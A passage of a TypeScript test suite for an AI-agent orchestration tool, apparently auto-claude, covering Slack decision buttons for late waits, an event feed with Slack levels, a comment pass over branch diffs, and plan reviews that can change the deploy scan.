    expect(tokenOf(w)).toMatch(/^[a-f0-9]{32}$/)
    // The tap deadline rides in the value: 27 min after the offer (one poll short of the 30 min timeout).
    expect(valueOf(w)).toMatch(/^[a-f0-9]{32}\.\d+$/)
    // Posted during the last step: its deadline is 27 min after that.
    const posted = Number(valueOf(w).split('.')[1]) * 1000 - 27 * MIN
    expect(posted).toBeLessThanOrEqual(w.clock.now())
    expect(posted).toBeGreaterThan(w.clock.now() - U - 2 * MIN)
    expect(offers(w)[0]!.text).toContain('past its within')
    expect(offers(w)[0]!.text).toContain('Decide below within 27 min')
    // Slack got the offer once, not also the plain "the model was asked" notice.
    expect(w.slack.filter(t => t.includes('a wait is late'))).toHaveLength(1)
    expect(w.notifies.some(n => n.includes('asked on Slack'))).toBe(true)
    expect((await cmd($, 'status')).text).toContain('asked on Slack')
    await w.clock.advance(2 * U)
    expect(offers(w)).toHaveLength(1)
    expect([...w.slack, ...w.notifies, w.files.get(LOG) ?? ''].join('\n')).not.toContain('tok-x')
  })

  test('keep waiting: no model turn, logged with who decided, and it is not offered again', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await offered($, w)
    w.agent.decisions[tokenOf(w)] = { choice: 'keep', user: 'U1', at: 1 }
    await w.clock.advance(4 * MIN)
    expect(w.notifies.some(n => n.includes('keeps waiting on Slack by U1'))).toBe(true)
    expect(decided(w)).toEqual([expect.objectContaining({ choice: 'keep', by: 'U1', why: 'late' })])
    for (let h = 8; h <= 11; h++) await w.clock.advance(U)
    expect(asked(w)).toHaveLength(0)
    expect(offers(w)).toHaveLength(1)
  })

  test('hand to the model: the model is asked as without Slack', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await offered($, w)
    w.agent.decisions[tokenOf(w)] = { choice: 'model', user: 'U1', at: 1 }
    await w.clock.advance(4 * MIN)
    expect(asked(w)).toHaveLength(1)
    expect(decided(w)).toEqual([expect.objectContaining({ choice: 'model', by: 'U1' })])
    await w.clock.advance(2 * U)
    expect(asked(w)).toHaveLength(1)
  })

  test('hold the line: marked held like a wait past twice its within, and polled no more', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await offered($, w)
    w.agent.decisions[tokenOf(w)] = { choice: 'hold', user: 'U1', at: 1 }
    await w.clock.advance(4 * MIN)
    expect(w.notifies.some(n => n.includes('blocked: train M31 blocked on Slack by U1 (late)'))).toBe(true)
    expect(decided(w)).toEqual([expect.objectContaining({ choice: 'hold', by: 'U1' })])
    const polls = w.runs.filter(r => r === `bash -lc ${AFTER}`).length
    await w.clock.advance(2 * U)
    expect(w.runs.filter(r => r === `bash -lc ${AFTER}`).length).toBe(polls)
    expect(asked(w)).toHaveLength(0)
  })

  test('unanswered for 30 min, or with the Worker unreachable, the model is asked: an unattended run never sits on it', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await offered($, w)
    w.agent.down = true
    await w.clock.advance(20 * MIN)
    expect(asked(w)).toHaveLength(0)
    await w.clock.advance(14 * MIN)
    expect(asked(w)).toHaveLength(1)
    expect(decided(w)).toEqual([expect.objectContaining({ choice: 'model', by: 'timeout' })])
    // A tap after that changes nothing.
    w.agent.down = false
    w.agent.decisions[tokenOf(w)] = { choice: 'hold', user: 'U1', at: 1 }
    await w.clock.advance(2 * U)
    expect(w.files.get(GOALS)).not.toMatch(/- \[!\] train M31/)
  })

  test('no buttons unless the Worker takes clicks (GET /health slack: true): the model is asked at once, as in 1.23.0', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await offered($, w, false)
    expect(offers(w)).toHaveLength(0)
    expect(asked(w)).toHaveLength(1)
  })

  test('a Slack that refuses the offer asks the model at once', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    w.slackDown = true
    await offered($, w)
    expect(offers(w)).toHaveLength(0)
    expect(asked(w)).toHaveLength(1)
  })

  test('the wait passing while an offer is pending drops it; a late tap is a no-op', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await offered($, w)
    w.cmdExit.set(AFTER, 0)
    await w.clock.advance(4 * MIN)
    expect(w.notifies.some(n => n.includes('wait over'))).toBe(true)
    w.agent.decisions[tokenOf(w)] = { choice: 'hold', user: 'U1', at: 1 }
    await w.clock.advance(2 * U)
    expect(w.files.get(GOALS)).not.toMatch(/- \[!\] train M31/)
    expect(asked(w)).toHaveLength(0)
  })

  test('a job that died goes to the model on the poll that sees it, not after 30 min of buttons; Slack hears it as news', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_SLACK_WEBHOOK = HOOK
    w.files.set('/home/.claude/linear-agent.json', JSON.stringify({ url: 'https://agent.test', token: 'tok-x' }))
    w.agent.slack = true
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE_LATE)
    expect(String((await ready($)).result)).toContain('Plan accepted')
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(4 * MIN)
    w.cmdExit.set(ALIVE, 1)
    await w.clock.advance(7 * MIN)
    expect(w.prompts.filter(p => p.includes('A wait looks dead'))).toHaveLength(1)
    expect(offers(w)).toHaveLength(0)
    expect(w.slack.filter(t => t.includes('a waited-on job looks dead'))).toHaveLength(1)
  })

  test('a short within leaves no time to decide before the line is held: the model is asked at once', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_SLACK_WEBHOOK = HOOK
    w.files.set('/home/.claude/linear-agent.json', JSON.stringify({ url: 'https://agent.test', token: 'tok-x' }))
    w.agent.slack = true
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] train M31 :: check: true :: after: ${AFTER} :: alive: ${ALIVE} :: within: 20m\n`)
    expect(String((await ready($)).result)).toContain('Plan accepted')
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(30 * MIN)
    expect(offers(w)).toHaveLength(0)
    expect(w.prompts.filter(p => p.includes('A wait looks late'))).toHaveLength(1)
  })
})

describe('the event feed and slackLevel (1.24.0)', () => {
  const AFTER = 'test -f /data/m31/done'
  const ALIVE = 'tmux has-session -t m31'
  const PROG = 'tail -1 /data/m31/metrics.log'
  const HOOK = 'https://hooks.slack.com/services/T0/B0/s3cret'
  const QUEUE_PROG = `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] train M31 :: check: true :: after: ${AFTER} :: alive: ${ALIVE} :: progress: ${PROG} :: every: 10m\n`
  const U = 10 * MIN
  const FEED = '/home/.claude/auto-claude/events/repo.jsonl'
  const events = (w: W) => (w.files.get(FEED) ?? '').split('\n').filter(l => l.trim() !== '').map(l => JSON.parse(l) as { id: number; at: string; repo: string; level: string; text: string })
  const offers = (w: W) => w.slackBodies.filter(b => (b.blocks ?? []).some(x => x.type === 'actions'))

  async function waiting($: Engine, w: W) {
    w.cmdExit.set(AFTER, 1)
    w.cmdExit.set(ALIVE, 0)
    w.cmdExit.set(PROG, 0)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start')
    w.files.set('/repo/.claude/auto-plan.md', PLAN)
    w.files.set(GOALS, QUEUE_PROG)
    expect(String((await ready($)).result)).toContain('Plan accepted')
    await w.clock.advance(1_200)
    await meet($, w)
    await w.clock.advance(TICK)
  }

  test('by default (decisions) nothing the run tells reaches Slack; every tell lands in the feed with a level and a growing id', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_SLACK_WEBHOOK = HOOK
    await waiting($, w)
    for (let h = 1; h <= 3; h++) {
      w.cmdOut.set(PROG, `ep ${h}`)
      await w.clock.advance(U + MIN)
    }
    w.cmdOut.set(PROG, 'ep 4 loss nan')
    w.cmdExit.set(PROG, 2)
    await w.clock.advance(U + MIN)
    expect(w.slack).toEqual([])
    const e = events(w)
    expect(e.length).toBeGreaterThan(4)
    expect(e.every(x => x.repo === '/repo')).toBe(true)
    expect(e.map(x => x.id)).toEqual([...e.map(x => x.id)].sort((a, b) => a - b))
    expect(new Set(e.map(x => x.id)).size).toBe(e.length)
    expect(e.filter(x => x.text.includes('progress: train M31 · waited') && x.text.includes('ep 3')).map(x => x.level)).toEqual(['info'])
    expect(e.some(x => x.level === 'attention' && x.text.startsWith('! progress:') && x.text.includes('loss nan'))).toBe(true)
    expect(e.some(x => x.level === 'attention' && x.text.includes('the model was asked to look'))).toBe(true)
    expect(e.some(x => x.level === 'info' && x.text.startsWith('merged into main'))).toBe(true)
    expect(w.files.get(FEED)).not.toContain('s3cret')
  })

  test('attention (from ~/.claude/auto-claude.json) posts what somebody may act on, not the news', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    w.files.set('/home/.claude/auto-claude.json', JSON.stringify({ slackWebhook: HOOK, slackLevel: 'attention' }))
    await waiting($, w)
    w.cmdOut.set(PROG, 'ep 1')
    await w.clock.advance(U + MIN)
    expect(w.slack).toEqual([])
    w.cmdOut.set(PROG, 'ep 2 loss nan')
    w.cmdExit.set(PROG, 2)
    await w.clock.advance(U + MIN)
    expect(w.slack.some(t => t.includes('! progress: train M31'))).toBe(true)
    expect(w.slack.some(t => t.includes('the model was asked to look'))).toBe(true)
    expect(w.slack.some(t => t.includes('merged into main') || (t.includes('progress: train M31 · waited') && t.includes('ep 1')))).toBe(false)
  })

  async function anomaly($: Engine, w: W) {
    w.env.AUTO_CLAUDE_SLACK_WEBHOOK = HOOK
    w.files.set('/home/.claude/linear-agent.json', JSON.stringify({ url: 'https://agent.test', token: 'tok-x' }))
    w.agent.slack = true
    await waiting($, w)
    w.cmdOut.set(PROG, 'ep 7 loss nan')
    w.cmdExit.set(PROG, 2)
    await w.clock.advance(U + MIN)
    return w.prompts.filter(p => p.includes('A wait looks anomalous'))
  }

  test('where Slack buttons are set up, a job that went wrong is posted by default as news, and the model is asked at once', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    const asked = await anomaly($, w)
    expect(offers(w)).toHaveLength(0)
    expect(w.slack.filter(t => t.includes('the model was asked to look'))).toHaveLength(1)
    expect(asked).toHaveLength(1)
    expect(events(w).some(x => x.level === 'attention' && x.text.includes('the model was asked to look'))).toBe(true)
  })

  test('off posts nothing, not even buttons, and the model is asked at once', { timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_SLACK_LEVEL = 'off'
    const asked = await anomaly($, w)
    expect(w.slack).toEqual([])
    expect(asked).toHaveLength(1)
  })

  test('the feed keeps its last 500 lines and ids keep growing across the cut', { timeoutMs: 180_000 }, async ($, on) => {
    const w = world(on)
    const old = Array.from({ length: 520 }, (_, i) => JSON.stringify({ id: 10_000_000_000_000 + i, at: 'x', repo: '/repo', level: 'info', text: `old ${i}` })).join('\n')
    w.files.set(FEED, `${old}\n`)
    await waiting($, w)
    const e = events(w)
    expect(e).toHaveLength(500)
    expect(e.at(-1)!.id).toBeGreaterThan(10_000_000_000_519)
    expect(e.some(x => x.text === 'old 0')).toBe(false)
  })
})

describe('the comment pass (1.26.0)', () => {
  const SHA = 'a'.repeat(40)
  const PATCH = 'diff --git a/counter.py b/counter.py\n+++ b/counter.py\n@@ -0,0 +1,3 @@\n+# increment the counter by one\n+def inc(n):\n+    return n + 1  # type: ignore\n'

  test('asked once at the first passing Stop, before the judge and without counting a failed check', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.headSha = SHA
    w.branchPatch = PATCH
    await planned($, w)
    const first = await $.classic.Stop(STOP)
    expect(first.block).toContain('Comment pass')
    expect(first.block).toContain('counter.py: # increment the counter by one')
    expect(first.block).toContain('suppression counter.py: type: ignore')
    expect(w.evaluations).toBe(0)
    expect(w.runs.some(r => r.includes(`diff --no-ext-diff --unified=0 ${SHA}..HEAD`))).toBe(true)
    expect(w.files.get(LOG)).toContain('"event":"comment-pass"')
    // The next Stop is judged even though the comments are still there.
    w.verdicts.push('{"clauses": [{"clause": "the goal", "evidence": "tests pass", "met": true}], "met": true, "reason": "tests pass"}')
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(w.evaluations).toBe(1)
    expect(w.files.get(GOALS)).toMatch(/- \[x\] add\(\) returns a\+b .*0 failed checks/)
  })

  test('not asked while the check fails, nor when the branch adds no comment', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.headSha = SHA
    w.branchPatch = PATCH
    await planned($, w)
    w.checkExit = 1
    expect((await $.classic.Stop(STOP)).block).toContain('exited 1')
    w.checkExit = 0
    w.branchPatch = 'diff --git a/counter.py b/counter.py\n+++ b/counter.py\n+def inc(n):\n+    return n + 1\n'
    w.verdicts.push('{"clauses": [{"clause": "the goal", "evidence": "tests pass", "met": true}], "met": true, "reason": "tests pass"}')
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(w.files.get(LOG) ?? '').not.toContain('comment-pass')
  })

  test('off by the commentPass option: judged at once, and the policy announces no pass', { timeoutMs: 30_000, options: { commentPass: false } }, async ($, on) => {
    const w = world(on)
    w.headSha = SHA
    w.branchPatch = PATCH
    await planned($, w)
    const sections = (await compose($)).sections.map((x: { text: string }) => x.text).join('\n')
    expect(sections).toContain('Subtract before you add')
    expect(sections).not.toContain('asks once for a pass')
    w.verdicts.push('{"clauses": [{"clause": "the goal", "evidence": "tests pass", "met": true}], "met": true, "reason": "tests pass"}')
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
    expect(w.evaluations).toBe(1)
  })

  test('a drill with AUTO_CLAUDE_DRILL_LOOP gets the loop policy and one pass over its folder', async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_DRILL = '/ws/worktrees/g1'
    w.env.AUTO_CLAUDE_DRILL_LOOP = '1'
    w.findOut = './src/app.py\n'
    w.files.set('/ws/worktrees/g1/src/app.py', "# SPDX-License-Identifier: MIT\n# print the greeting\nprint('hello')\n")
    await $.session.start({ cwd: '/ws', surface: 'terminal', isInteractive: false })
    const sections = (await compose($)).sections.map((x: { text: string }) => x.text).join('\n')
    expect(sections).toContain('auto-claude milestone')
    const first = await $.classic.Stop(STOP)
    expect(first.block).toContain('src/app.py: # print the greeting')
    expect((await $.classic.Stop(STOP)).block).toBeUndefined()
  })

  test('a relative drill folder is read from where the session started, so a cd keeps the worktree (1.53.0)', async ($, on) => {
    const w = world(on)
    w.env.AUTO_CLAUDE_DRILL = 'worktrees/g1'
    w.env.AUTO_CLAUDE_DRILL_LOOP = '1'
    await $.session.start({ cwd: '/ws', surface: 'terminal', isInteractive: false })
    w.cwd = '/ws/worktrees/g1'
    expect((await $.tool.call({ tool: 'Write', file_path: '/ws/worktrees/g1/slug.py', content: 'x' } as never)).deny).toBeUndefined()
    expect((await $.tool.call({ tool: 'Write', file_path: '/ws/notes.txt', content: 'x' } as never)).deny).toContain('/ws/worktrees/g1')
    const sections = (await compose($)).sections.map((x: { text: string }) => x.text).join('\n')
    expect(sections).toContain('Before the turn ends, put that next rung in your last commit message')
  })
})

describe('the comment pass after a rebase (1.68.0)', () => {
  const SHA = 'a'.repeat(40)
  const MB = 'b'.repeat(40)
  const LANDED = 'diff --git a/scripts/connect.js b/scripts/connect.js\n+++ b/scripts/connect.js\n@@ -0,0 +1 @@\n+// retry the edge once before giving up\n'
  const OWN = 'diff --git a/src/member.js b/src/member.js\n+++ b/src/member.js\n@@ -0,0 +1 @@\n+// open sign-up for this account only\n'

  async function firstStop($: Engine, w: W): Promise<string> {
    w.headSha = SHA
    w.branchBase = MB
    w.branchPatches = { [`${SHA}..HEAD`]: LANDED + OWN, [`${MB}..HEAD`]: OWN }
    await planned($, w)
    return (await $.classic.Stop(STOP)).block ?? ''
  }

  test('a branch rebased off the commit it started at lists only what it adds over the default ref (1.68.0)', async ($, on) => {
    const w = world(on)
    const block = await firstStop($, w)
    expect(block).toContain('src/member.js: // open sign-up for this account only')
    expect(block).not.toContain('connect.js')
    expect(w.runs.some(r => r.includes(`merge-base HEAD origin/main`))).toBe(true)
    expect(w.runs.some(r => r.includes(`diff --no-ext-diff --unified=0 ${MB}..HEAD`))).toBe(true)
  })

  test('a branch that merged the default ref in lists only its own lines too (1.68.0)', async ($, on) => {
    const w = world(on)
    w.ancestors = [`${SHA} HEAD`, `${SHA} ${MB}`]
    const block = await firstStop($, w)
    expect(block).toContain('src/member.js')
    expect(block).not.toContain('connect.js')
  })

  test('a stacked branch that was not rebased still reads from the commit it started at, so its parent is not listed (1.68.0)', { timeoutMs: 30_000 }, async ($, on) => {
    const w = world(on)
    w.ancestors = [`${SHA} HEAD`]
    w.headSha = SHA
    w.branchBase = MB
    w.branchPatches = { [`${SHA}..HEAD`]: OWN, [`${MB}..HEAD`]: LANDED + OWN }
    await planned($, w)
    const block = (await $.classic.Stop(STOP)).block ?? ''
    expect(block).toContain('src/member.js')
    expect(block).not.toContain('connect.js')
    expect(w.runs.some(r => r.includes(`diff --no-ext-diff --unified=0 ${SHA}..HEAD`))).toBe(true)
  })
})

// ---- 1.27.0: a long run reviews its plan between milestones

describe('plan review (1.27.0)', () => {
  const PLAN_PATH = '/repo/.claude/auto-plan.md'
  const reviewPrompts = (w: W) => w.prompts.filter(p => p.includes('[auto-claude] Plan review'))

  test('after planReviewMerges merges, the next milestone waits for a review; accepted, it starts', { timeoutMs: 30_000, options: { planReviewMerges: 1, planReviewHours: 0 } }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(w.pushes.some(p => p.includes('HEAD:main') && p.includes(WT1))).toBe(true)
    // Milestone 2 is not started: the review comes first.
    expect(w.adds.some(a => a.includes(WT2))).toBe(false)
    expect(reviewPrompts(w)).toHaveLength(1)
    expect(reviewPrompts(w)[0]).toContain('1 milestone(s) merged since the plan was last accepted')
    expect(reviewPrompts(w)[0]).toContain('Merged since the last plan: add() returns a+b')
    expect((await cmd($, 'status')).text).toContain('phase plan')
    // A review needs no new line, and keeps the round.
    w.files.set(PLAN_PATH, `${PLAN}- 2026-12-08: review: sub is still needed; no change\n`)
    expect(String((await ready($)).result)).toContain('Plan review accepted: 1 milestone(s) pending')
    await w.clock.advance(1_200)
    expect(w.adds.at(-1)).toBe(`git -C /repo worktree add ${WT2} -b ${BR2} origin/main`)
    expect(w.notifies.some(n => n.includes('plan reviewed'))).toBe(true)
    const events = (w.files.get(LOG) ?? '').split('\n').filter(l => l.trim() !== '').map(l => JSON.parse(l) as Record<string, unknown>)
    expect(events.filter(e => e.event === 'plan-review')).toHaveLength(1)
    expect(events.filter(e => e.event === 'plan-reviewed')).toHaveLength(1)
    // The count starts again from the review: one more merge would be due, none before.
    expect(reviewPrompts(w)).toHaveLength(1)
  })

  // 1.91.0: a review is made while the run only waits.
  const GO = 'test -f /data/go'
  const WAITS = `- [ ] add() returns a+b :: check: python3 -m unittest -q test_add\n- [ ] sub() returns a-b :: check: python3 -m unittest -q test_sub :: after: ${GO}\n- [ ] mul() returns a*b :: check: python3 -m unittest -q test_mul :: after: ${GO}2\n`
  const hourly = { timeoutMs: 60_000, options: { planReviewMerges: 0, planReviewHours: 1 } }
  async function inAWait($: Engine, w: W) {
    w.cmdExit.set(GO, 1)
    w.cmdExit.set(`${GO}2`, 1)
    await $.session.start({ cwd: '/repo', surface: 'terminal', isInteractive: true })
    await cmd($, 'start --once')
    w.files.set(PLAN_PATH, PLAN)
    w.files.set(GOALS, WAITS)
    await ready($)
    await w.clock.advance(1_200)
    await meet($, w)
    await turnEnd($)
  }
  const pass = async (w: W, ms: number) => {
    for (let i = 0; i < ms; i += 30 * MIN) await w.clock.advance(Math.min(30 * MIN, ms - i))
  }

  test('a review that falls due while the run only waits is made then, and the milestone whose wait ends starts at once (1.91.0)', hourly, async ($, on) => {
    const w = world(on)
    await inAWait($, w)
    await pass(w, 50 * MIN)
    expect(reviewPrompts(w)).toHaveLength(0)
    await pass(w, 12 * MIN)
    expect(reviewPrompts(w)).toHaveLength(1)
    expect(String((await ready($)).result)).toContain('Plan review accepted')
    await pass(w, 2 * 60 * MIN)
    w.cmdExit.set(GO, 0)
    await w.clock.advance(TICK)
    await w.clock.advance(200)
    expect(w.adds.at(-1)).toContain(WT2)
    expect(reviewPrompts(w)).toHaveLength(1)
  })

  test('a standstill has one review however long it lasts; the next one comes once something has ended (1.91.0)', hourly, async ($, on) => {
    const w = world(on)
    await inAWait($, w)
    await pass(w, 62 * MIN)
    await ready($)
    await pass(w, 5 * 60 * MIN)
    expect(reviewPrompts(w)).toHaveLength(1)
    w.cmdExit.set(GO, 0)
    await w.clock.advance(TICK)
    await w.clock.advance(1_200)
    expect(w.adds.at(-1)).toContain(WT2)
    await meet($, w)
    await turnEnd($)
    await pass(w, 60 * MIN)
    expect(reviewPrompts(w)).toHaveLength(2)
  })

  test('a wait that ends during the review starts its milestone once the plan is accepted (1.91.0)', hourly, async ($, on) => {
    const w = world(on)
    await inAWait($, w)
    await pass(w, 62 * MIN)
    expect(reviewPrompts(w)).toHaveLength(1)
    w.cmdExit.set(GO, 0)
    await w.clock.advance(2 * TICK)
    expect(w.adds.some(a => a.includes(WT2))).toBe(false)
    await ready($)
    await w.clock.advance(1_200)
    expect(w.adds.at(-1)).toContain(WT2)
  })

  test('a review in a wait comes only once no PR ships and a person in the session has been quiet for two minutes (1.91.0)', hourly, async ($, on) => {
    const w = world(on)
    w.github = true
    w.checks = '[{"bucket":"pending"}]'
    await inAWait($, w)
    await pass(w, 80 * MIN)
    expect(reviewPrompts(w)).toHaveLength(0)
    await $.prompt.submit({ text: 'what does it wait for?', origin: { kind: 'composer' } } as never)
    await turnStart($)
    await turnEnd($)
    w.checks = '[{"bucket":"pass"}]'
    await w.clock.advance(TICK)
    await w.clock.advance(TICK)
    expect(w.merged).toHaveLength(1)
    expect(reviewPrompts(w)).toHaveLength(0)
    for (let i = 0; i < 4; i++) await w.clock.advance(TICK)
    expect(reviewPrompts(w)).toHaveLength(1)
  })

  test('between milestones built back to back the review is asked for seconds after the turn, not two minutes (1.91.0)', { timeoutMs: 30_000, options: { planReviewMerges: 1, planReviewHours: 0 } }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await meet($, w)
    await turnEnd($)
    await w.clock.advance(TICK)
    await w.clock.advance(TICK)
    expect(reviewPrompts(w)).toHaveLength(1)
    expect(w.adds.some(a => a.includes(WT2))).toBe(false)
  })

  // 1.92.0: a line of goals.md that looks like a milestone and cannot be read.
  const ODD = '- [?] div() returns a/b :: check: python3 -m unittest -q test_div'
  const noReviews = { timeoutMs: 60_000, options: { planReviewMerges: 0, planReviewHours: 0 } }
  const addOdd = (w: W) => w.files.set(GOALS, `${w.files.get(GOALS)}${ODD}\n`)
  const ticks = async (w: W, n: number) => {
    for (let i = 0; i < n; i++) await w.clock.advance(TICK)
  }

  test('a line that cannot be read is asked for in a plan review before the next milestone, and built once it is put right (1.92.0)', noReviews, async ($, on) => {
    const w = world(on)
    await planned($, w)
    addOdd(w)
    await meet($, w)
    await turnEnd($)
    await ticks(w, 2)
    expect(reviewPrompts(w)).toHaveLength(1)
    expect(reviewPrompts(w)[0]).toContain('1 line(s) of goals.md cannot be read')
    expect(reviewPrompts(w)[0]).toContain(`> ${ODD}`)
    expect(w.adds.some(a => a.includes(WT2))).toBe(false)
    expect(String((await ready($)).result)).toContain(`cannot be read; write it as`)
    w.files.set(GOALS, w.files.get(GOALS)!.replace('[?]', '[ ]'))
    expect(String((await ready($)).result)).toContain('Plan review accepted: 2 milestone(s) pending')
    await w.clock.advance(1_200)
    await meet($, w)
    await turnEnd($)
    await ticks(w, 1)
    expect(w.adds.at(-1)).toContain('div-returns-a-b')
    expect(reviewPrompts(w)).toHaveLength(1)
  })

  test('a line that comes last, or while the final check runs, keeps the run from finishing without it (1.92.0)', noReviews, async ($, on) => {
    const w = world(on)
    w.finalJobExit = null
    await planned($, w)
    await meet($, w)
    await w.clock.advance(TICK)
    await meet($, w)
    await turnEnd($)
    for (let i = 0; i < 6 && w.finalJobStarts === 0; i++) await w.clock.advance(TICK)
    expect(w.finalJobStarts).toBe(1)
    addOdd(w)
    w.finalJobExit = 0
    w.files.set('/repo/worktrees/auto-final.job/exit', '0\n')
    await ticks(w, 4)
    expect(w.notifies.some(n => n.includes('finished:'))).toBe(false)
    expect(reviewPrompts(w)).toHaveLength(1)
    w.files.set(GOALS, w.files.get(GOALS)!.replace('- [?] div', 'not now: div'))
    expect(String((await ready($)).result)).toContain('Plan review accepted')
    await ticks(w, 4)
    expect(w.notifies.at(-1)).toContain('finished: the final check passed')
    expect(w.notifies.at(-1)).not.toContain('cannot be read')
  })

  test('a readable line added while the final check runs is built before the run finishes (1.92.0)', noReviews, async ($, on) => {
    const w = world(on)
    w.finalJobExit = null
    await planned($, w)
    await meet($, w)
    await w.clock.advance(TICK)
    await meet($, w)
    for (let i = 0; i < 6 && w.finalJobStarts === 0; i++) await w.clock.advance(TICK)
    w.files.set(GOALS, `${w.files.get(GOALS)}${ODD.replace('[?]', '[ ]')}\n`)
    w.finalJobExit = 0
    w.files.set('/repo/worktrees/auto-final.job/exit', '0\n')
    await ticks(w, 3)
    expect(w.notifies.some(n => n.includes('finished:'))).toBe(false)
    expect(w.adds.at(-1)).toContain('div-returns-a-b')
  })

  test('a review that never puts the line right is not asked for again, and the end of the run names the line (1.92.0)', { ...noReviews, timeoutMs: 120_000 }, async ($, on) => {
    const w = world(on)
    await planned($, w)
    await meet($, w)
    await w.clock.advance(TICK)
    addOdd(w)
    await meet($, w)
    await turnEnd($)
    for (let i = 0; i < 400 && !w.notifies.some(n => n.includes('finished:')); i++) await w.clock.advance(TICK)
    expect(reviewPrompts(w)).toHaveLength(1)
    expect(w.notifies.some(n => n.includes('the plan review was not accepted') && n.includes(ODD.slice(0, 60)))).toBe(true)
    expect(w.notifies.at(-1)).toContain('finished: the final check passed')
    expect(w.notifies.at(-1)).toContain(`1 line(s) of goals.md cannot be read and were not built: "${ODD.slice(0, 60)}`)
  })

  // artifact-meter, 2026-12-15 (~/.cache/auto-claude/problems-20261215/): the run began with this scan, which
  // gitleaks 8 refuses (-q); the plan review at 02:25Z accepted `Scan: bash scripts/scan.sh`, the record kept
  // the old scan, and every deploy after it failed its scan.
  const OLD_SCAN = 'cargo audit && gitleaks detect --no-git --source . --redact -q'
  const PLAN_SCAN = PLAN_DEPLOY.replace('Scan: none (a test fixture)', `Scan: \`${OLD_SCAN}\``)
  const scans = (w: W, scan: string) => w.runs.filter(a => a.startsWith('bash -lc ') && a.includes(scan)).length

  test('a review that changes the Scan line takes effect: the next deploy runs the new scan, and the person is told (1.62.0)', { timeoutMs: 30_000, options: { planReviewMerges: 1, planReviewHours: 0 } }, async ($, on) => {
    const w = world(on)
    await planned($, w, PLAN_SCAN)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(scans(w, OLD_SCAN)).toBeGreaterThanOrEqual(1)
    expect(reviewPrompts(w)).toHaveLength(1)
    const before = scans(w, OLD_SCAN)
    w.files.set(PLAN_PATH, PLAN_SCAN.replace(`Scan: \`${OLD_SCAN}\``, 'Scan: `bash scripts/scan.sh`'))
    expect(String((await ready($)).result)).toContain('Plan review accepted')
    await w.clock.advance(1_200)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(scans(w, OLD_SCAN)).toBe(before)
    expect(scans(w, 'bash scripts/scan.sh')).toBeGreaterThanOrEqual(1)
    expect(w.notifies.some(n => n.includes('plan reviewed') && n.includes('deploy changed to') && n.includes('scan `bash scripts/scan.sh`'))).toBe(true)
    expect((await cmd($, 'status')).text).toContain('scan `bash scripts/scan.sh` first')
    const reviewed = (w.files.get(LOG) ?? '').split('\n').find(l => l.includes('"event":"plan-reviewed"'))
    expect(reviewed).toContain('bash scripts/scan.sh')
  })

  test('a scan changed by a review is told from before the run by its own scan of the start commit, not by what the old scan printed (1.62.0)', { timeoutMs: 30_000, options: { planReviewMerges: 1, planReviewHours: 0 } }, async ($, on) => {
    const w = world(on)
    // The old scan passes, so the run keeps an empty set of known findings for it.
    const plan = PLAN_DEPLOY.replace('Scan: none (a test fixture)', 'Scan: `scan-tool --old`')
    await planned($, w, plan)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    const deploys = deployRuns(w).length
    expect(deploys).toBeGreaterThanOrEqual(1)
    // The new scan prints a finding that was already there where the run started.
    w.scanHead = { code: 1, out: 'B105 mon.py:193 hardcoded password\n' }
    w.scanBase = { code: 1, out: 'B105 mon.py:193 hardcoded password\n' }
    w.files.set(PLAN_PATH, plan.replace('scan-tool --old', 'scan-tool --new'))
    expect(String((await ready($)).result)).toContain('Plan review accepted')
    await w.clock.advance(1_200)
    await meet($, w)
    for (let i = 0; i < 6; i++) await w.clock.advance(TICK)
    expect(w.runs.some(a => a.includes('worktree add --detach /repo/worktrees/auto-scan-base'))).toBe(true)
    expect(w.files.get(GOALS) ?? '').not.toContain('did not print before the run')
    expect(deployRuns(w).length).toBeGreaterThan(deploys)
  })

  test('under a committed .claude/auto-deploy.json a review that edits the Scan line changes nothing and tells nothing (1.62.0)', { timeoutMs: 30_000, options: { planReviewMerges: 1, planReviewHours: 0 } }, async ($, on) => {
    const w = world(on)
    w.files.set('/repo/.claude/auto-deploy.json', '{"command": "bash scripts/deploy.sh"}')
